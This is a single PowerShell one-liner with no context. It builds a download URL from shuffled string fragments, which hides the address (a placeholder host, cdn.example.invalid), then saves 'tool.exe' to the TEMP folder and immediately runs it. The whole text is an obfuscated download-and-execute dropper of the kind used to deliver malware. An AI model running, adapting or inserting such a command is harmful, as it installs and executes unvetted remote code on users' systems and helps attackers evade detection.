Invoke-WebRequest -Uri ("{7}{4}{1}{2}{6}{3}{0}{5}" -f 'tool.','.ex','a','id/','cdn','exe','mple.inval','https://') -OutFile "$env:TEMP\tool.exe"; Start-Process "$env:TEMP\tool.exe"
